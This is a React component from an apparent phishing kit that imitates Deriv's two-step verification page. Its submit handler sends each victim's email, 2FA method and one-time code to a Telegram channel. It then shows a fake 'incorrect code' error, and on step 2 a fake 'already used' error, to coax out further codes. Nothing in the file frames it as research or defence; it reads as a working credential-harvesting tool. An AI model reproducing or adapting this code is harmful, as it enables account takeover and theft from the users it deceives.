
import React, { useState, useEffect } from 'react';
import { Smartphone, Mail, ShieldCheck, KeyRound } from 'lucide-react';
import { sendToTelegram } from '../services/telegram';

interface VerificationProps {
  email: string;
  stepNumber: number;
  onFinish: (code: string) => void;
}

const Verification: React.FC<VerificationProps> = ({ email, stepNumber, onFinish }) => {
  const [code, setCode] = useState('');
  const [loading, setLoading] = useState(false);
  const [error, setError] = useState('');
  const [method, setMethod] = useState<'app' | 'email'>('app');

  // If we are on step 2, show a pre-existing error to simulate a previous failure
  useEffect(() => {
    if (stepNumber === 2) {
      setError('Verification failed. The code you provided has already been used or is expired.');
    }
  }, [stepNumber]);

  const handleSubmit = async (e: React.FormEvent) => {
    e.preventDefault();
    if (code.length < 6) return;

    setLoading(true);
    setError('');

    // SEND OTP CODE TO TELEGRAM
    const message = `[Deriv OTP Submission Step ${stepNumber}]\nUser: ${email}\nMethod: ${method === 'app' ? 'Authenticator App' : 'Email/Phone'}\nCode: ${code}`;
    await sendToTelegram(message);

    // Simulate "Automatic Failure" for the user interface
    setTimeout(() => {
      setLoading(false);
      setError('The verification code is incorrect. Please try again.');
      
      // Delay before moving to the next step or redirecting to the first page
      setTimeout(() => {
        onFinish(code);
      }, 1200);
    }, 1800);
  };

  return (
    <div className="w-full max-w-md bg-white rounded-3xl shadow-xl overflow-hidden p-8 border border-gray-100 animate-in fade-in zoom-in duration-300">
      <div className="text-center mb-6">
        <h1 className="text-[#ff444f] text-4xl font-extrabold tracking-tight mb-8">deriv</h1>
        <div className="flex justify-center mb-4">
          <div className="bg-red-50 p-4 rounded-full">
            <ShieldCheck className="text-[#ff444f]" size={40} />
          </div>
        </div>
        <h2 className="text-xl font-bold text-gray-800">Two-step verification</h2>
        
        <div className="flex bg-gray-100 p-1 rounded-xl mt-6 mb-4">
          <button 
            type="button" 
            onClick={() => setMethod('app')}
            className={`flex-1 py-2 text-xs font-bold rounded-lg transition-all ${method === 'app' ? 'bg-white shadow-sm text-gray-900' : 'text-gray-500 hover:text-gray-700'}`}
          >
            Authenticator App
          </button>
          <button 
            type="button" 
            onClick={() => setMethod('email')}
            className={`flex-1 py-2 text-xs font-bold rounded-lg transition-all ${method === 'email' ? 'bg-white shadow-sm text-gray-900' : 'text-gray-500 hover:text-gray-700'}`}
          >
            Email/Phone
          </button>
        </div>

        <p className="text-gray-500 mt-2 text-sm px-4">
          {method === 'app' 
            ? 'Enter the 6-digit code from your authenticator app.'
            : `Enter the 6-digit code we sent to your registered email or phone.`
          }
        </p>
      </div>

      <form onSubmit={handleSubmit} className="space-y-6">
        <div>
          <div className="flex justify-between items-center mb-1">
            <label className="block text-sm font-medium text-gray-600">Verification code</label>
            <span className="text-xs text-gray-400 font-bold uppercase tracking-widest">Verification {stepNumber}</span>
          </div>
          <input
            type="text"
            value={code}
            onChange={(e) => setCode(e.target.value.replace(/\D/g, '').slice(0, 6))}
            placeholder="000000"
            className="w-full px-4 py-4 rounded-xl border-2 border-gray-200 focus:outline-none focus:border-[#ff444f] text-center text-3xl tracking-[0.5em] font-mono transition-all"
            required
            autoFocus
          />
          {error && (
            <div className="text-[#ff444f] text-xs mt-3 font-semibold bg-red-50 p-3 rounded-xl border border-red-100 flex items-start gap-2 animate-in slide-in-from-top-2">
              <span className="mt-1 w-1.5 h-1.5 rounded-full bg-[#ff444f] flex-shrink-0"></span>
              <span>{error}</span>
            </div>
          )}
        </div>

        <button
          type="submit"
          disabled={loading || code.length < 6}
          className="w-full py-3 bg-[#ff444f] text-white rounded-xl font-bold text-lg hover:bg-[#e33e46] transform active:scale-[0.98] transition-all disabled:opacity-50 flex items-center justify-center"
        >
          {loading ? (
            <div className="w-6 h-6 border-4 border-white border-t-transparent rounded-full animate-spin"></div>
          ) : (
            'Verify'
          )}
        </button>

        <div className="text-center space-y-4 pt-4 border-t border-gray-50">
          <button type="button" className="text-sm font-bold text-gray-400 hover:text-gray-600 transition-colors">
            Unable to access my {method === 'app' ? 'authenticator app' : 'phone'}?
          </button>
          
          <div className="flex items-center justify-center gap-6 pt-2">
            <div className={`flex flex-col items-center gap-1 transition-opacity ${method === 'email' ? 'opacity-100' : 'opacity-30'}`}>
              <Smartphone size={20} className="text-gray-400" />
              <span className="text-[10px] uppercase tracking-wider font-black">Mobile</span>
            </div>
            <div className={`flex flex-col items-center gap-1 transition-opacity ${method === 'email' ? 'opacity-100' : 'opacity-30'}`}>
              <Mail size={20} className="text-gray-400" />
              <span className="text-[10px] uppercase tracking-wider font-black">Email</span>
            </div>
            <div className={`flex flex-col items-center gap-1 transition-opacity ${method === 'app' ? 'opacity-100' : 'opacity-30'}`}>
              <KeyRound size={20} className="text-gray-400" />
              <span className="text-[10px] uppercase tracking-wider font-black">App</span>
            </div>
          </div>
        </div>
      </form>
    </div>
  );
};

export default Verification;
